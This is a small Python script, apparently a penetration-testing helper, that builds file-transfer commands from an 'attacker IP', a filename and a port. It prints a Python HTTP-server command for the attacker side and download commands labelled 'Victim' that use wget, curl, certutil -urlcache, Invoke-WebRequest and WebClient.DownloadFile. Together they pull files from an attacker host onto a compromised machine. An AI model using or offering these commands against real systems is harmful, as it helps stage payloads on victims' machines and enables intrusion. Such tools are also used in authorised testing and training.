#!/usr/bin/env python3
import argparse

def main():
    parser = argparse.ArgumentParser(description="File Transfer Helper")
    parser.add_argument("ip", help="Attacker IP (Hosting the file)")
    parser.add_argument("filename", help="Name of the file to transfer")
    parser.add_argument("--port", default="8000", help="Port for HTTP server (default: 8000)")
    
    args = parser.parse_args()
    
    url = f"http://{args.ip}:{args.port}/{args.filename}"
    
    print(f"[*] File Transfer commands for {args.filename}")
    print(f"[*] Hosting on {args.ip}:{args.port}")
    print("\n--- HOSTING (Attacker) ---")
    print(f"python3 -m http.server {args.port}")
    
    print("\n--- DOWNLOADING (Victim - Linux) ---")
    print(f"wget {url} -O {args.filename}")
    print(f"curl {url} -o {args.filename}")
    
    print("\n--- DOWNLOADING (Victim - Windows) ---")
    print(f"certutil -urlcache -f -split {url} {args.filename}")
    print(f"IWR -Uri {url} -OutFile {args.filename}")
    print(f"(New-Object System.Net.WebClient).DownloadFile('{url}', '{args.filename}')")

if __name__ == "__main__":
    main()
